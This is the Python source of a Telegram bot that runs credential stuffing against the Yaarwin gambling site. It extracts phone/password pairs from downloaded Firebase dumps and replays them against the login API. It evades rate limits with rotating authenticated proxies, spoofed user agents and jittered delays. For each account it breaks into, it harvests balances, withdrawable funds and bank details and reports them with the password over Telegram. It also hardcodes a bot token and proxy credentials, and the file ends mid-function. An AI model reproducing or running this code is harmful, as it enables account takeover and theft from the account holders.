#!/usr/bin/env python3
"""\nYaarwin Bot - ULTIMATE FIXED v26\n- Chrome refresh only (no data delete)\n- Wrong pass/Locked = instant skip (no retry)\n- Payment removed (fast)\n- Date filter: /success today, /balance today, etc.\n"""
import os
import sys
import time
import logging
import requests
import re
import gc
import json
import asyncio
import hashlib
import uuid
import random
from datetime import datetime, date
from telegram import Update, ReplyKeyboardMarkup, InlineKeyboardMarkup, InlineKeyboardButton
from telegram.ext import Application, CommandHandler, CallbackQueryHandler, MessageHandler, ContextTypes, filters

BOT_TOKEN = "9287958720:AAGLWsL5ky1ObXPNe5bvS3OoK1SvT_kFJtE"
STOP_NOW = False

# OFFICIAL DOMAINS
OFFICIAL_DOMAINS = [
    "yaarwin.click",
    "yaarwin.club", 
    "yaarwin.net",
    "yaarwin.org",
    "yaarwin.sbs",
    "yaarwin.xyz",
]

DOMAIN_INDEX = 0
DOMAIN_FAIL_COUNT = {}
MAX_DOMAIN_FAILS = 3

VIP_REQUIREMENTS = {0: 0, 1: 3000, 2: 30000, 3: 200000, 4: 2000000, 5: 20000000}
VIP_REWARDS = {1: {"level_up": 60, "monthly": 0}, 2: {"level_up": 180, "monthly": 0}, 3: {"level_up": 690, "monthly": 200}, 4: {"level_up": 1290, "monthly": 600}, 5: {"level_up": 6900, "monthly": 1600}}

USER_DATA_FILE = "yaarwin_user_data.json"
SUCCESS_HISTORY_FILE = "yaarwin_success_history.json"

logging.basicConfig(format="%(asctime)s - %(levelname)s - %(message)s", level=logging.INFO)
logger = logging.getLogger(__name__)

# ============================
# DOMAIN MANAGEMENT
# ============================

def get_current_domain():
    global DOMAIN_INDEX
    return OFFICIAL_DOMAINS[DOMAIN_INDEX % len(OFFICIAL_DOMAINS)]

def switch_domain():
    global DOMAIN_INDEX, DOMAIN_FAIL_COUNT
    old_domain = get_current_domain()
    DOMAIN_INDEX = (DOMAIN_INDEX + 1) % len(OFFICIAL_DOMAINS)
    new_domain = get_current_domain()
    DOMAIN_FAIL_COUNT = {}
    logger.info("Domain switched: " + old_domain + " -> " + new_domain)
    return new_domain

def test_domain(domain):
    try:
        proxy = proxy_manager.get_proxy(ignore_cooldown=False) if "proxy_manager" in globals() else ""
        proxies = {"http": proxy, "https": proxy} if proxy else None
        resp = requests.get("https://" + domain, timeout=6, allow_redirects=True, proxies=proxies)
        return resp.status_code == 200
    except:
        return False

def find_working_domain():
    global DOMAIN_INDEX
    for i in range(len(OFFICIAL_DOMAINS)):
        idx = (DOMAIN_INDEX + i) % len(OFFICIAL_DOMAINS)
        domain = OFFICIAL_DOMAINS[idx]
        if test_domain(domain):
            DOMAIN_INDEX = idx
            logger.info("Working domain found: " + domain)
            return domain
    return get_current_domain()

def get_base_url():
    return "https://" + get_current_domain()

def get_login_url():
    return get_base_url() + "/#/login"

def get_main_url():
    return get_base_url() + "/#/main"

def get_vip_url():
    return get_base_url() + "/#/vip"

def get_first_deposit_url():
    return get_base_url() + "/#/activity/FirstRecharge"

# ============================
# DATA STORAGE
# ============================

def load_user_data():
    try:
        if os.path.exists(USER_DATA_FILE):
            with open(USER_DATA_FILE, "r") as f:
                return json.load(f)
    except:
        pass
    return {}

def save_user_data(data):
    try:
        folder = os.path.dirname(USER_DATA_FILE)
        if folder:
            os.makedirs(folder, exist_ok=True)
        with open(USER_DATA_FILE, "w") as f:
            json.dump(data, f, indent=2)
    except Exception as e:
        logger.error("save_user_data error: " + str(e))

def get_user_data(user_id):
    all_data = load_user_data()
    user_id_str = str(user_id)
    if user_id_str not in all_data:
        all_data[user_id_str] = {"firebase_url": None, "skip_count": 0}
        save_user_data(all_data)
    return all_data[user_id_str]

def set_user_data(user_id, key, value):
    all_data = load_user_data()
    user_id_str = str(user_id)
    if user_id_str not in all_data:
        all_data[user_id_str] = {"firebase_url": None, "skip_count": 0}
    all_data[user_id_str][key] = value
    save_user_data(all_data)

def load_success_history():
    try:
        if os.path.exists(SUCCESS_HISTORY_FILE):
            with open(SUCCESS_HISTORY_FILE, "r") as f:
                return json.load(f)
    except:
        pass
    return {}

def save_success_history(data):
    try:
        folder = os.path.dirname(SUCCESS_HISTORY_FILE)
        if folder:
            os.makedirs(folder, exist_ok=True)
        with open(SUCCESS_HISTORY_FILE, "w") as f:
            json.dump(data, f, indent=2)
    except Exception as e:
        logger.error("save_success_history error: " + str(e))

def add_success(user_id, result):
    history = load_success_history()
    user_id_str = str(user_id)
    if user_id_str not in history:
        history[user_id_str] = []
    result_copy = dict(result)
    result_copy["timestamp"] = time.strftime("%Y-%m-%d %H:%M:%S")
    result_copy["time"] = time.strftime("%I:%M %p")
    result_copy["date"] = time.strftime("%Y-%m-%d")
    history[user_id_str].append(result_copy)
    save_success_history(history)

def get_user_success(user_id):
    history = load_success_history()
    user_id_str = str(user_id)
    return history.get(user_id_str, [])

def get_user_success_by_date(user_id, target_date):
    """Filter success history by date (YYYY-MM-DD or 'today')"""
    all_success = get_user_success(user_id)
    if target_date.lower() == "today":
        target_date = time.strftime("%Y-%m-%d")
    return [s for s in all_success if s.get("date", "") == target_date]

def clear_user_success(user_id):
    history = load_success_history()
    user_id_str = str(user_id)
    if user_id_str in history:
        history[user_id_str] = []
        save_success_history(history)

def fetch_firebase_detailed(url, retries=3):
    if not url.endswith(".json"):
        url = url.rstrip("/") + "/.json"
    last_err = "Unknown error"
    headers = {"User-Agent": "Mozilla/5.0", "Connection": "close"}
    for attempt in range(1, retries + 1):
        try:
            resp = requests.get(url, headers=headers, timeout=(15, 60))
            if resp.status_code != 200:
                return None, f"HTTP {resp.status_code}", len(resp.content)
            size_bytes = len(resp.content)
            return resp.json(), None, size_bytes
        except requests.Timeout:
            last_err = "Download timeout (server slow or file too big)"
        except ValueError:
            return None, "Invalid JSON response from Firebase URL", 0
        except Exception as e:
            last_err = str(e)[:120]
        if attempt < retries:
            time.sleep(2)
    return None, last_err, 0

def fetch_firebase(url):
    data, _, _ = fetch_firebase_detailed(url)
    return data

def parse_balance(balance_str):
    try:
        clean = balance_str.replace("₹", "").replace(",", "").strip()
        return float(clean)
    except:
        return 0.0

# ============================
# DIRECT API CONFIG
# ============================

API_BASE_URL = "https://api.yaarwapi62in.com/api/webapi"
REQUEST_DELAY = 2.0  # Seconds between each login request
PROXY_URL = ""       # Optional single proxy override
PROXY_LIST = [
    "http://bxynddpn:zbvctz2ebxyz@45.38.107.97:6014",
    "http://bxynddpn:zbvctz2ebxyz@38.154.185.97:6370",
    "http://bxynddpn:zbvctz2ebxyz@198.46.161.42:5092",
    "http://bxynddpn:zbvctz2ebxyz@64.137.10.153:5803",
    "http://bxynddpn:zbvctz2ebxyz@104.164.49.38:7693",
    "http://bxynddpn:zbvctz2ebxyz@23.26.71.145:5628",
    "http://bxynddpn:zbvctz2ebxyz@104.239.107.47:5699",
    "http://bxynddpn:zbvctz2ebxyz@23.229.19.94:8689",
    "http://bxynddpn:zbvctz2ebxyz@2.57.20.2:6983",
    "http://bxynddpn:zbvctz2ebxyz@198.154.89.151:6242",
]
PROXY_CONFIG_FILE = "yaarwin_proxies.json"
PROXY_COOLDOWN_NETWORK = 180   # 3 min on repeated network/timeout errors
PROXY_COOLDOWN_RATELIMIT = 300 # 5 min on 429/403
PROXY_MAX_CONSEC_FAILS = 2     # Enter cooldown after N consecutive fails

USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 16; Pixel 10) AppleWebKit/537.36 (KHTML, like Gecko) Edg/153.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 15; SM-S938B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; OnePlus 12) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; Redmi Note 13 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 15; Pixel 9 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; SM-A546E) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; Vivo V30) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; Realme GT 6) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/134.0.0.0 Mobile Safari/537.36",
]

def get_random_user_agent():
    return random.choice(USER_AGENTS)

def get_jitter_delay(base_delay):
    if base_delay <= 0:
        return 0.0
    low = base_delay * 0.75
    high = base_delay * 1.25
    return random.uniform(low, high)

def mask_proxy(proxy):
    """Hide proxy credentials in logs/Telegram messages."""
    if not proxy:
        return "DIRECT"
    if "@" in proxy:
        return proxy.split("@", 1)[1]
    return proxy

class ProxyManager:
    def __init__(self, initial_proxies):
        self.proxies = []
        self.stats = {}
        self.index = 0
        self._load(initial_proxies)

    def _default_stat(self):
        return {
            "success": 0,
            "fail": 0,
            "consec_fails": 0,
            "rate_limits": 0,
            "cooldown_until": 0.0,
            "avg_latency": 0.0,
            "last_ip": "",
            "last_error": "",
        }

    def _load(self, initial_proxies):
        loaded = None
        try:
            if os.path.exists(PROXY_CONFIG_FILE):
                with open(PROXY_CONFIG_FILE, "r") as f:
                    data = json.load(f)
                    if isinstance(data, list) and data:
                        loaded = [p.strip() for p in data if str(p).strip()]
        except Exception as e:
            logger.warning("Failed to load proxy config: " + str(e))
        self.proxies = loaded if loaded is not None else list(initial_proxies)
        for p in self.proxies:
            self.stats[p] = self._default_stat()

    def save(self):
        try:
            with open(PROXY_CONFIG_FILE, "w") as f:
                json.dump(self.proxies, f, indent=2)
        except Exception as e:
            logger.error("Failed to save proxy config: " + str(e))

    def add_proxy(self, proxy_url):
        proxy_url = proxy_url.strip()
        if not proxy_url:
            return False, "Empty proxy URL"
        if proxy_url in self.proxies:
            return False, "Proxy already exists"
        self.proxies.append(proxy_url)
        self.stats[proxy_url] = self._default_stat()
        self.save()
        return True, f"Added {mask_proxy(proxy_url)}"

    def remove_proxy(self, idx_1based):
        if idx_1based < 1 or idx_1based > len(self.proxies):
            return False, "Invalid proxy number"
        removed = self.proxies.pop(idx_1based - 1)
        self.stats.pop(removed, None)
        if self.index >= len(self.proxies):
            self.index = 0
        self.save()
        return True, f"Removed {mask_proxy(removed)}"

    def reset_cooldowns(self):
        for p in self.proxies:
            st = self.stats.setdefault(p, self._default_stat())
            st["consec_fails"] = 0
            st["cooldown_until"] = 0.0
            st["last_error"] = ""

    def get_proxy(self, exclude=None, ignore_cooldown=False):
        if PROXY_URL:
            return PROXY_URL
        if not self.proxies:
            return ""
        now = time.time()
        exclude_set = set(exclude or [])
        n = len(self.proxies)

        # Round-robin among healthy, non-excluded proxies
        for i in range(n):
            idx = (self.index + i) % n
            p = self.proxies[idx]
            if p in exclude_set:
                continue
            st = self.stats.setdefault(p, self._default_stat())
            if ignore_cooldown or st["cooldown_until"] <= now:
                self.index = (idx + 1) % n
                return p

        # If all healthy are excluded/cooling, pick the one whose cooldown expires soonest
        candidates = [p for p in self.proxies if p not in exclude_set] or self.proxies
        best = min(candidates, key=lambda p: self.stats.setdefault(p, self._default_stat())["cooldown_until"])
        return best

    def report_success(self, proxy, latency=0.0):
        if not proxy or proxy not in self.stats:
            return
        st = self.stats[proxy]
        st["success"] += 1
        st["consec_fails"] = 0
        st["cooldown_until"] = 0.0
        st["last_error"] = ""
        if latency > 0:
            if st["avg_latency"] == 0:
                st["avg_latency"] = round(latency, 2)
            else:
                st["avg_latency"] = round((st["avg_latency"] * 0.7) + (latency * 0.3), 2)

    def report_failure(self, proxy, reason="", status_code=None):
        if not proxy or proxy not in self.stats:
            return
        st = self.stats[proxy]
        st["fail"] += 1
        st["consec_fails"] += 1
        st["last_error"] = str(reason)[:80]
        now = time.time()
        if status_code in (429, 403):
            st["rate_limits"] += 1
            st["cooldown_until"] = now + PROXY_COOLDOWN_RATELIMIT
            logger.warning(f"Proxy {mask_proxy(proxy)} cooled down ({PROXY_COOLDOWN_RATELIMIT}s) due to HTTP {status_code}")
        elif st["consec_fails"] >= PROXY_MAX_CONSEC_FAILS:
            # Escalate cooldown slightly on repeated failures (capped at 15 min)
            duration = min(PROXY_COOLDOWN_NETWORK * (st["consec_fails"] - PROXY_MAX_CONSEC_FAILS + 1), 900)
            st["cooldown_until"] = now + duration
            logger.warning(f"Proxy {mask_proxy(proxy)} cooled down ({duration}s) after {st['consec_fails']} fails: {st['last_error']}")

    def test_single(self, proxy, timeout=8):
        t0 = time.time()
        try:
            resp = requests.get(
                "https://api.ipify.org?format=json",
                proxies={"http": proxy, "https": proxy},
                timeout=timeout,
            )
            latency = round(time.time() - t0, 2)
            if resp.status_code == 200:
                ip = resp.json().get("ip", "unknown")
                st = self.stats.setdefault(proxy, self._default_stat())
                st["last_ip"] = ip
                self.report_success(proxy, latency)
                return True, ip, latency, ""
            self.report_failure(proxy, f"HTTP {resp.status_code}", status_code=resp.status_code)
            return False, "", latency, f"HTTP {resp.status_code}"
        except Exception as e:
            latency = round(time.time() - t0, 2)
            err = str(e)[:60]
            self.report_failure(proxy, err)
            return False, "", latency, err

    def get_summary_lines(self):
        now = time.time()
        lines = []
        for idx, p in enumerate(self.proxies, 1):
            st = self.stats.setdefault(p, self._default_stat())
            cd_left = int(max(0, st["cooldown_until"] - now))
            if cd_left > 0:
                status = f"⏳ Cooldown ({cd_left}s)"
            elif st["fail"] > 0 and st["success"] == 0:
                status = "❌ Fail"
            else:
                status = "✅ OK"
            lat = f"{st['avg_latency']}s" if st["avg_latency"] else "-"
            ip = st["last_ip"] or "-"
            lines.append(
                f"{idx}. `{mask_proxy(p)}` — {status}\n"
                f"   OK:{st['success']} | Fail:{st['fail']} | 429/403:{st['rate_limits']} | Lat:{lat} | IP:`{ip}`"
            )
        return lines

proxy_manager = ProxyManager(PROXY_LIST)

def get_next_proxy(exclude=None):
    return proxy_manager.get_proxy(exclude=exclude)

def make_signature(payload_without_sig_and_ts):
    filtered = {k: v for k, v in payload_without_sig_and_ts.items() if v != "" and v is not None}
    raw = json.dumps(filtered, separators=(",", ":"), sort_keys=True)
    return hashlib.md5(raw.encode("utf-8")).hexdigest().upper()

def build_signed_payload(data):
    payload = dict(data)
    payload["language"] = 0
    payload["random"] = uuid.uuid4().hex
    payload["signature"] = make_signature(payload)
    payload["timestamp"] = int(time.time())
    return payload

def normalize_phone(phone):
    p = re.sub(r"\D", "", str(phone))
    if len(p) == 10:
        return "91" + p
    return p

# ============================
# GAME BOT (DIRECT HTTP API - FAST)
# ============================

class GameBot:
    def __init__(self, phone, password):
        self.phone = phone
        self.password = password
        self.driver = None
        self.session = None
        self.token = None
        self.token_header = "Bearer "
        self.wallet = "N/A"
        self.vip_level = "0"
        self.vip_next_level = "1"
        self.vip_bet_progress = ""
        self.vip_level_up_rewards = []
        self.first_deposit = []
        self.upi_id = None
        self.upi_name = None
        self.bank_name = None
        self.bank_number = None
        self.upi_status = "Not Added"
        self.bank_status = "Not Added"
        self.success = False
        self.reason = ""
        self.arwallet = "N/A"
        self.safe_balance = "N/A"
        self.withdrawable = "N/A"
        self.total_exp = "0"
        self.payout_days = "0"
        self.vip_status = ""
        self.current_domain = get_current_domain()
        self.domain_switched = False
        self.proxy = ""
        self.user_agent = get_random_user_agent()
        self.is_proxy_error = False
        self.last_status_code = None

    def _base_headers(self):
        origin = "https://" + self.current_domain
        headers = {
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json;charset=UTF-8",
            "Origin": origin,
            "Referer": origin + "/",
            "ar-origin": origin,
            "x-app-type": "H5",
            "User-Agent": self.user_agent,
        }
        if self.token:
            headers["Authorization"] = f"{self.token_header}{self.token}"
        return headers

    def _post(self, endpoint, extra_data=None, timeout=15):
        url = f"{API_BASE_URL}/{endpoint}"
        payload = build_signed_payload(extra_data or {})
        t0 = time.time()
        try:
            resp = self.session.post(url, json=payload, headers=self._base_headers(), timeout=timeout)
            latency = time.time() - t0
            self.last_status_code = resp.status_code
            if resp.status_code in (403, 429):
                self.is_proxy_error = True
                proxy_manager.report_failure(self.proxy, f"HTTP {resp.status_code}", status_code=resp.status_code)
                return {"code": -resp.status_code, "msg": f"HTTP {resp.status_code} rate-limit/block"}
            resp.raise_for_status()
            proxy_manager.report_success(self.proxy, latency)
            return resp.json()
        except (requests.exceptions.ProxyError, requests.exceptions.ConnectTimeout, requests.exceptions.ReadTimeout, requests.exceptions.ConnectionError) as e:
            self.is_proxy_error = True
            proxy_manager.report_failure(self.proxy, str(e)[:80])
            raise

    def setup(self, exclude_proxies=None):
        try:
            self.session = requests.Session()
            self.proxy = proxy_manager.get_proxy(exclude=exclude_proxies)
            if self.proxy:
                self.session.proxies.update({"http": self.proxy, "https": self.proxy})
            return True
        except Exception as e:
            self.reason = "Session error: " + str(e)[:60]
            return False

    def check_stop(self):
        global STOP_NOW
        return STOP_NOW

    def fast_login(self):
        try:
            if self.check_stop():
                self.reason = "Stopped"
                return False

            login_data = {
                "adId": "",
                "deviceId": uuid.uuid4().hex,
                "fbc": "",
                "fbcId": "",
                "fbp": "",
                "logintype": "mobile",
                "packId": "",
                "phonetype": 1,
                "pixelId": "",
                "pwd": str(self.password),
                "username": normalize_phone(self.phone),
            }

            delay = get_jitter_delay(REQUEST_DELAY)
            if delay > 0:
                slept = 0.0
                while slept < delay:
                    if self.check_stop():
                        self.reason = "Stopped"
                        return False
                    step = min(0.1, delay - slept)
                    time.sleep(step)
                    slept += step

            res = self._post("Login", login_data, timeout=15)
            if res.get("code") == 0 and res.get("data", {}).get("token"):
                self.token = res["data"]["token"]
                self.token_header = res["data"].get("tokenHeader", "Bearer ")
                self.success = True
                return True

            code = res.get("code")
            msg_code = res.get("msgCode")
            msg = res.get("msg") or "Login failed"
            self.reason = f"{msg} (code={code}, msgCode={msg_code})"
            return False
        except requests.Timeout:
            self.reason = "Login timeout"
            return False
        except Exception as e:
            self.reason = "Error: " + str(e)[:60]
            return False

    def get_all_details_real(self):
        if not self.token:
            return
        self._extract_main_page()
        self._extract_vip_real()
        self._extract_payment()

    def _extract_main_page(self):
        try:
            res = self._post("GetUserInfo", {}, timeout=12)
            if res.get("code") == 0:
                d = res.get("data") or {}
                logger.info(f"GetUserInfo keys={list(d.keys())} amount={d.get('amount')}")
                amt = None
                for key in ("amount", "totalAmount", "balance", "totalBalance", "wallet", "userAmount", "money", "availableBalance"):
                    val = d.get(key)
                    if val is not None and str(val).strip() != "":
                        try:
                            fval = float(str(val).replace(",", "").strip())
                            if amt is None or fval > amt:
                                amt = fval
                        except (ValueError, TypeError):
                            pass
                if amt is not None:
                    self.wallet = f"₹{amt:.2f}"
                recharge_times = d.get("userRechargeTimes", 0)
                if recharge_times and int(recharge_times) > 0:
                    self.first_deposit = [f"Recharged {recharge_times}x"]

            # Fallback: if GetUserInfo gave 0 or N/A, also check GetBalance / GetSafeAmount
            if self.wallet in ("N/A", "₹0.00"):
                for ep in ("GetBalance", "GetUserAmount", "GetSafeAmount"):
                    try:
                        rb = self._post(ep, {}, timeout=10)
                        if rb.get("code") == 0:
                            bd = rb.get("data") or {}
                            logger.info(f"{ep} data={bd}")
                            if isinstance(bd, dict):
                                for key in ("amount", "balance", "totalBalance", "totalAmount", "safeAmount", "money"):
                                    val = bd.get(key)
                                    if val is not None and str(val).strip() != "":
                                        try:
                                            fval = float(str(val).replace(",", "").strip())
                                            if ep == "GetSafeAmount" and fval > 0:
                                                self.safe_balance = f"₹{fval:.2f}"
                                            elif fval > 0:
                                                self.wallet = f"₹{fval:.2f}"
                                                break
                                        except (ValueError, TypeError):
                                            pass
                            elif isinstance(bd, (int, float, str)):
                                try:
                                    fval = float(str(bd).replace(",", "").strip())
                                    if fval > 0:
                                        self.wallet = f"₹{fval:.2f}"
                                except (ValueError, TypeError):
                                    pass
                        if self.wallet not in ("N/A", "₹0.00"):
                            break
                    except Exception:
                        pass
        except Exception as e:
            logger.warning("GetUserInfo error: " + str(e)[:60])

    def _extract_vip_real(self):
        try:
            res = self._post("GetVipUsers", {}, timeout=12)
            if res.get("code") == 0:
                d = res.get("data") or {}
                lvl = int(d.get("vipLevel", 0))
                exp = d.get("exp", 0)
                self.vip_level = str(lvl)
                self.vip_next_level = str(lvl + 1)
                self.total_exp = str(exp)
                self.payout_days = str(d.get("settlementDate", 0))

            res_detail = self._post("GetVipUserLevelDetail", {}, timeout=12)
            if res_detail.get("code") == 0:
                items = res_detail.get("data") or []
                rewards = []
                for item in items:
                    v_id = item.get("id")
                    cur_exp = item.get("currentExp", 0)
                    upg = item.get("upgrade", 0)
                    if str(v_id) == str(self.vip_next_level):
                        self.vip_bet_progress = f"{cur_exp}/{upg}"
                    if item.get("upgradeStatus") == 1:
                        amt = str(VIP_REWARDS.get(int(v_id), {}).get("level_up", 0)) if str(v_id).isdigit() else "0"
                        rewards.append({"type": f"VIP{v_id} Level Up", "amount": amt, "status": "Receive"})
                self.vip_level_up_rewards = rewards
        except Exception as e:
            logger.warning("VIP API error: " + str(e)[:60])

    def _extract_payment(self):
        try:
            res = self._post("getWithdrawals", {"withdrawid": 1}, timeout=12)
            if res.get("code") != 0:
                return
            d = res.get("data") or {}
            rule = d.get("withdrawalsrule") or {}
            can_w = rule.get("canWithdrawAmount")
            if can_w is not None:
                fcan = float(can_w)
                self.withdrawable = f"₹{fcan:.2f}"
                if fcan > 0 and self.wallet in ("N/A", "₹0.00"):
                    self.wallet = f"₹{fcan:.2f}"
            bank_name = d.get("lastBandCarkName")
            if bank_name:
                self.bank_name = str(bank_name)
                self.bank_status = "Added"
            w_list = d.get("withdrawalslist") or []
            if w_list:
                self.bank_status = "Added"
        except Exception as e:
            logger.warning("Withdraw API error: " + str(e)[:60])

    def close(self):
        try:
            if self.session:
                self.session.close()
        except Exception:
            pass
        self.session = None
        gc.collect()


async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    user_data = get_user_data(user_id)
    current = get_current_domain()

    msg = (
        "🎮 Yaarwin Bot - ULTIMATE v26\n"
        "🌐 Current Domain: " + current + "\n"
        "🔄 Auto-switch: ON (page load fail = next domain)\n\n"
        "Commands:\n"
        "/setfirebase <url> - Set Firebase URL\n"
        "/setskip <number> - Set skip count\n"
        "/login - Start login (FAST SERIAL)\n"
        "/stop - STOP\n\n"
        "📊 Filter Commands:\n"
        "/success - ALL (sorted by balance)\n"
        "/success today - TODAY only\n"
        "/balance - Only with money\n"
        "/balance today - TODAY only\n"
        "/firstdeposit - Only with claimable FD\n"
        "/firstdeposit today - TODAY only\n"
        "/vip - Only with VIP rewards\n"
        "/vip today - TODAY only\n"
        "/nobalance - Only zero balance\n"
        "/nobalance today - TODAY only\n\n"
        "/clearsuccess - Clear\n"
        "/status - Settings"
    )

    if user_data.get("firebase_url"):
        msg += "\n✅ Firebase Set | Skip: " + str(user_data.get("skip_count", 0))
    else:
        msg += "\n❌ Set Firebase! /setfirebase <url>"

    await update.message.reply_text(msg, reply_markup=get_main_keyboard())


CLEAN_DB_FILE = "yaarwin_clean_db.json"

PHONE_KEYS = {"phone", "phonenumber", "phone_number", "number", "num", "mobile", "mob", "tel", "contact", "username", "user"}
PASS_KEYS = {"password", "pass", "pwd", "passcode", "passwd", "psw"}

def load_clean_db():
    try:
        if os.path.exists(CLEAN_DB_FILE):
            with open(CLEAN_DB_FILE, "r") as f:
                return json.load(f)
    except Exception:
        pass
    return {}

def save_clean_db(data):
    try:
        folder = os.path.dirname(CLEAN_DB_FILE)
        if folder:
            os.makedirs(folder, exist_ok=True)
        with open(CLEAN_DB_FILE, "w") as f:
            json.dump(data, f)
    except Exception as e:
        logger.error("save_clean_db error: " + str(e))

def extract_users_from_firebase_with_stats(obj, parent_key=""):
    found = []
    seen = set()
    stats = {"total_rows": 0, "valid": 0, "skipped_no_pass": 0, "duplicates": 0}

    def walk(node, key_name=""):
        if isinstance(node, dict):
            lower_map = {str(k).strip().lower(): v for k, v in node.items()}
            has_scalar = any(not isinstance(v, (dict, list)) for v in lower_map.values())
            phone = None
            pwd = None

            for k in PHONE_KEYS:
                if k in lower_map and lower_map[k] not in (None, "") and not isinstance(lower_map[k], (dict, list)):
                    phone = str(lower_map[k]).strip()
                    break

            for k in PASS_KEYS:
                if k in lower_map and lower_map[k] not in (None, "") and not isinstance(lower_map[k], (dict, list)):
                    pwd = str(lower_map[k]).strip()
                    break

            if not phone and pwd and key_name:
                digits = re.sub(r"\D", "", str(key_name))
                if 10 <= len(digits) <= 13:
                    phone = digits

            if phone and pwd:
                stats["total_rows"] += 1
                digits = re.sub(r"\D", "", phone)
                if 10 <= len(digits) <= 13:
                    pair = (digits, pwd)
                    if pair in seen:
                        stats["duplicates"] += 1
                    else:
                        seen.add(pair)
                        found.append({"phone": digits, "password": pwd})
                        stats["valid"] += 1
                    return
            elif phone and not pwd and has_scalar:
                stats["total_rows"] += 1
                stats["skipped_no_pass"] += 1
                return

            for k, v in node.items():
                if isinstance(v, (dict, list)):
                    walk(v, str(k))
        elif isinstance(node, list):
            for item in node:
                walk(item, "")

    walk(obj, parent_key)
    return found, stats

async def setfirebase_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not context.args:
        await update.message.reply_text("Usage: /setfirebase <url>")
        return
    firebase_url = context.args[0]
    set_user_data(user_id, "firebase_url", firebase_url)
    set_user_data(user_id, "skip_count", 0)

    await update.message.reply_text("⏳ Downloading & cleaning Firebase data...")

    data, err, size_bytes = await asyncio.to_thread(fetch_firebase_detailed, firebase_url)
    if err or not data:
        await update.message.reply_text(
            f"❌ Firebase download failed!\nReason: `{err or 'Empty data'}`",
            parse_mode="Markdown",
        )
        return

    clean_users, stats = await asyncio.to_thread(extract_users_from_firebase_with_stats, data)
    all_db = load_clean_db()
    all_db[str(user_id)] = clean_users
    save_clean_db(all_db)

    size_label = f"{size_bytes / (1024 * 1024):.2f} MB" if size_bytes >= 1024 * 1024 else f"{size_bytes / 1024:.1f} KB"

    await update.message.reply_text(
        "✅ **Firebase Cleaned & Ready!**\n\n"
        f"📦 File size: `{size_label}`\n"
        f"📥 Total rows scanned: `{stats['total_rows']}`\n"
        f"✅ Valid (Phone + Pass): `{stats['valid']}`\n"
        f"⏭ Skipped (No Pass): `{stats['skipped_no_pass']}`\n"
        f"♻️ Duplicates removed: `{stats['duplicates']}`\n\n"
        "Ab neeche **`🚀 Start Login`** button dabao (ya `/login` bhejo)!",
        reply_markup=get_main_keyboard(),
        parse_mode="Markdown",
    )


async def setskip_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not context.args:
        await update.message.reply_text("Usage: /setskip <number>")
        return
    try:
        skip = int(context.args[0])
        if skip < 0:
            skip = 0
        set_user_data(user_id, "skip_count", skip)
        await update.message.reply_text("✅ Skip: " + str(skip) + "\nSend /login")
    except:
        await update.message.reply_text("❌ Enter a number!")


async def stop_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global STOP_NOW
    STOP_NOW = True
    await update.message.reply_text("🛑 STOPPED!")


async def status_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    user_data = get_user_data(user_id)
    success_list = get_user_success(user_id)
    current = get_current_domain()
    msg = (
        "ℹ️ Settings:\n"
        "🌐 Domain: " + current + "\n"
        "Firebase: " + ("✅" if user_data.get("firebase_url") else "❌") + "\n"
        "Skip: " + str(user_data.get("skip_count", 0)) + "\n"
        "History: " + str(len(success_list)) + " IDs"
    )
    await update.message.reply_text(msg, reply_markup=get_main_keyboard())


def sort_by_balance(success_list):
    def get_balance(item):
        return parse_balance(item.get("balance", "₹0"))
    return sorted(success_list, key=get_balance, reverse=True)


def format_success_entry(s, idx=None):
    msg = ""
    if idx is not None:
        msg += "┌─────────────────────┐\n"
        msg += "│ #" + str(idx + 1) + " | " + s.get("time", "?") + "\n"
    else:
        msg += "┌─────────────────────┐\n"

    msg += (
        "│ 📱 " + s.get("phone", "N/A") + "\n"
        "│ 🔑 " + s.get("password", "N/A") + "\n"
        "│ 💰 " + s.get("balance", "N/A") + "\n"
    )

    if s.get("withdrawable") and s["withdrawable"] != "N/A":
        msg += "│ 💵 Withdrawable: " + s["withdrawable"] + "\n"
    if s.get("safe") and s["safe"] != "N/A":
        msg += "│ 🛡️ Safe: " + s["safe"] + "\n"
    if s.get("arwallet") and s["arwallet"] != "N/A":
        msg += "│ 💳 ARWallet: " + s["arwallet"] + "\n"

    if s.get("vip_status"):
        msg += "│ 👑 " + s["vip_status"] + "\n"
    elif s.get("vip_level") and s["vip_level"] != "0":
        msg += "│ 👑 VIP: " + s["vip_level"] + "\n"
        if s.get("vip_bet_progress"):
            msg += "│ 📈 Bet: " + s["vip_bet_progress"] + "\n"
    else:
        msg += "│ 👑 VIP 0\n"

    if s.get("total_exp") and s["total_exp"] != "0":
        msg += "│ 📊 Total EXP: " + s["total_exp"] + "\n"
    if s.get("payout_days") and s["payout_days"] != "0":
        msg += "│ 📅 Payout: " + s["payout_days"] + " Days\n"

    if s.get("vip_level_up_rewards"):
        for reward in s["vip_level_up_rewards"]:
            r_type = reward.get("type", "Level Up")
            amt = reward.get("amount", "0")
            status = reward.get("status", "Unknown")
            if status == "Receive":
                msg += "│ 🟢 " + r_type + ": ₹" + amt + " | Receive (GREEN)\n"
            elif status == "Received":
                msg += "│ ⬜ " + r_type + ": ₹" + amt + " | Received (Done)\n"
            else:
                msg += "│ ❓ " + r_type + ": ₹" + amt + " | " + status + "\n"

